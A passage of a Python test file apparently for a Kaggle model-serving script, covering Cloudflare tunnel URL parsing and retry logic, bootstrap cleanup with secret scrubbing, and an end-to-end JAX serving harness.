    assert serve_kaggle.TRYCLOUDFLARE_RE.search("https://api.trycloudflare.com/tunnel") is None
    assert serve_kaggle.TRYCLOUDFLARE_RE.search("https://update.trycloudflare.com") is None
    assert serve_kaggle.TRYCLOUDFLARE_RE.search("https://www.trycloudflare.com") is None
    assert serve_kaggle.TRYCLOUDFLARE_RE.search("https://good-fox-1.trycloudflare.com/extra") is None
    m_ok = serve_kaggle.TRYCLOUDFLARE_RE.search("INF | https://good-fox-1.trycloudflare.com |")
    assert m_ok is not None and m_ok.group(0) == "https://good-fox-1.trycloudflare.com"

    fake_cf = tmp_path / "fake_cf.sh"
    fake_cf.write_text(
        "#!/bin/sh\n"
        'for a in "$@"; do\n'
        '  if [ "$a" = "http2" ]; then\n'
        '    echo "INF | https://api.trycloudflare.com/tunnel"\n'
        '    echo "INF | https://retry-http2-ok.trycloudflare.com"\n'
        "    sleep 10\n"
        "    exit 0\n"
        "  fi\n"
        "done\n"
        'echo "ERR quic blocked"\n'
        "exit 1\n",
        encoding="utf-8",
    )
    fake_cf.chmod(0o755)
    shutdown_ev = threading.Event()
    tm = serve_kaggle.TunnelManager(fake_cf, 8000, shutdown_ev=shutdown_ev, log_fn=lambda *_: None)
    try:
        url = tm.start(attempts=2, wait_s=5.0)
        assert url == "https://retry-http2-ok.trycloudflare.com"
        assert tm.is_alive()

        # probe_and_heal aborts immediately if current_url changed (does NOT clobber newer tunnel)
        start_called = [False]
        orig_start = tm.start

        def _spy_start(*a: Any, **kw: Any) -> str | None:
            start_called[0] = True
            return orig_start(*a, **kw)

        monkeypatch.setattr(tm, "start", _spy_start)
        monkeypatch.setattr(serve_kaggle.socket, "getaddrinfo", lambda *a: (_ for _ in ()).throw(OSError("dns")))

        def _flip_url() -> None:
            time.sleep(0.05)
            with tm._lock:
                tm.url = "https://newer-tunnel-2.trycloudflare.com"

        t_flip = threading.Thread(target=_flip_url)
        t_flip.start()
        assert tm.probe_and_heal({}, wait_s=0.3, poll_s=0.05) is None
        t_flip.join(timeout=2.0)
        assert not start_called[0]

        # probe_and_heal wakes immediately on shutdown_ev
        t0 = time.monotonic()
        shutdown_ev.set()
        assert tm.probe_and_heal({}, wait_s=5.0, poll_s=5.0) is None
        assert time.monotonic() - t0 < 0.5
    finally:
        tm.stop()
    assert not tm.is_alive() and tm.current_url() is None


def test_serve_kaggle_bootstrap_worker_signal_and_cleanup(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Verify `run_bootstrap` unlinks `runtime_cfg.json`, reports unexpected signal death, and `_run_safely` scrubs."""
    events: list[tuple[str, dict[str, Any]]] = []
    monkeypatch.setattr(serve_kaggle, "publish_event", lambda cfg, phase, **kw: events.append((phase, kw)))
    monkeypatch.setattr(serve_kaggle, "run_preflight", lambda cfg: tmp_path)
    monkeypatch.setattr(serve_kaggle, "install_pure_venv", lambda venv_dir, cfg, manifest: Path(sys.executable))
    monkeypatch.setattr(serve_kaggle, "ENGINE_B64", "")

    app_dir = tmp_path / "app"
    app_dir.mkdir()
    (app_dir / "qwen38_kaggle_worker.py").write_text("# dummy", encoding="utf-8")

    class _FakeSigProc:
        def poll(self) -> int | None:
            return None

        def wait(self) -> int:
            return -9  # SIGKILL (OOM killer)

        def send_signal(self, _sig: int) -> None:
            return None

    monkeypatch.setattr(serve_kaggle.subprocess, "Popen", lambda *a, **kw: _FakeSigProc())
    cfg = serve_kaggle.resolve_cfg({"mode": "serve", "tunnel": False, "api_key": "sk-secret-bootstrap"})
    rc = serve_kaggle.run_bootstrap(cfg, base_tmp=tmp_path)
    assert rc == -9
    assert not (app_dir / "runtime_cfg.json").exists()
    assert any(ph == "failed" and "signal 9" in str(kw.get("tail", "")) for ph, kw in events)

    # _run_safely catches unexpected exceptions and publishes failed event
    events.clear()
    rc_err = serve_kaggle._run_safely(cfg, "bootstrap", lambda _c: (_ for _ in ()).throw(RuntimeError("boom sk-secret-bootstrap")))
    assert rc_err == 1
    assert any(ph == "failed" and kw.get("step") == "bootstrap" for ph, kw in events)


# ---------------------------------------------------------------------------
# End-to-End CPU TP=8 Smoke Harness (`tests/harness_serve.py`)
# ---------------------------------------------------------------------------


def test_harness_serve_e2e_tp8() -> None:
    """Run full E2E CPU TP=8 harness (`tests/harness_serve.py`) under 60 s."""
    import jax

    if len(jax.devices()) != 8:
        pytest.skip("Requires XLA_FLAGS=--xla_force_host_platform_device_count=8")
    harness = _load_script_module("_qwen38_harness_serve", REPO_ROOT / "tests" / "harness_serve.py")
    res = harness.run_harness(verbose=False)
    assert res["elapsed_s"] < 60.0, f"Harness exceeded 60s budget: {res}"
    assert res["mtp_steps"] > 0
    assert res["prefix_hits"] >= 1 and res["snap_pins"] >= 1 and res["snap_parks"] >= 1 and res["snap_hits"] >= 1
    assert res["aot_exported"] > 0 and res["rejected"] >= 1
